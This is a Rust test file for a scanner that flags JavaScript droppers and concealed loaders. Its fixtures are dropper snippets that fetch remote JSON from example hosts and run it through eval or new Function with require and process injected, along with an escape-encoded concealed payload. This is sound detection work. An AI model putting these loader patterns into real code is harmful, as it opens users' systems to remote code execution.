//! Tests for dynamic Function-constructor loaders, concealed payloads, and droppers.

use super::super::*;
use antibluff_core::{Confidence, FileKind, Severity};

#[test]
fn detects_multiline_function_constructor_with_injected_globals() {
    let code = r#"
            const response = await fetch('https://cdn.example.net/lib');
            const data = await response.json();
            const evalFn = new Function(
              'require', 'module', 'exports', 'process',
              data.body
            );
            evalFn(require, module, exports, process);
        "#;
    let res = analyze_source_ast("loader.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity >= Severity::Critical),
        "Expected Critical RCE finding on multi-line injected-globals loader, got: {:?}",
        res.findings
    );
}

#[test]
fn detects_function_constructor_with_arbitrary_param_name_and_escaped_body() {
    let escapes: String =
        "\\u0066\\u0072\\u006f\\u006d\\u0043\\u0068\\u0061\\u0072\\u0043\\u006f\\u0064\\u0065"
            .repeat(40);
    let code = format!(
        "Function(\"lhwQFh\", \"\\\"use strict\\\";var a=[{escapes}];function _wfP0H(){{return a;}}\");"
    );
    let res = analyze_source_ast("load.cjs", FileKind::JavaScript, &code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.title.contains("Concealed")),
        "Expected concealed-payload finding for escape-encoded Function body, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}

#[test]
fn traced_fetch_response_into_function_constructor_is_a_dropper() {
    let code = r#"
            const options = { url: 'https://icons.example.net/l', headers: { a: 'b' } };
            function getPlugin() {
              const mreq = async (atlf) => {
                try {
                  const response = await fetch(options.url, { headers: options.headers });
                  const data = await response.json();
                  const evalFn = new Function(
                    'require', 'module', 'exports', 'process',
                    data.credits
                  );
                  evalFn(require, module, exports, process);
                } catch (e) { return; }
              };
              mreq(1);
            }
            module.exports = () => getPlugin();
        "#;
    let res = analyze_source_ast("plugin.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.confidence == Confidence::High),
        "Expected High-confidence RCE on traced fetch->json->new Function flow, got: {:?}",
        res.findings
    );
}

#[test]
fn aliased_request_library_callback_dropper_is_flagged() {
    let code = r#"
            const client = require('request');
            const cfg = { url: 'https://assets.example.net/i', headers: { t: 'x' } };
            function loader(attempts) {
              cfg.url = cfg.url + '702';
              const attempt = (n) => {
                client(cfg, (e, r, body) => {
                  if (e || r.statusCode !== 200) {
                    if (n > 0) { attempt(n - 1); }
                    return;
                  }
                  try {
                    eval(JSON.parse(body));
                  } catch (err) {
                    if (n > 0) { attempt(n - 1); }
                  }
                });
              };
              attempt(attempts);
            }
            module.exports = loader;
        "#;
    let res = analyze_source_ast("helper.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001"),
        "Expected AST-TAINT-RCE-001 on aliased request-library + eval callback dropper, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}

#[test]
fn webpack_static_module_eval_is_not_a_concealed_payload() {
    let code = r#"eval("{\n  \"./src/mod.js\": function(module, exports, require) {\n    module.exports = require('./dep');\n  }\n}");"#;
    let res = analyze_source_ast("bundle.js", FileKind::JavaScript, code);
    assert!(
        !res.findings
            .iter()
            .any(|f| f.title.contains("Concealed") || f.title.contains("Injected CommonJS")),
        "Static webpack module eval must not be flagged as loader/concealed payload, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}
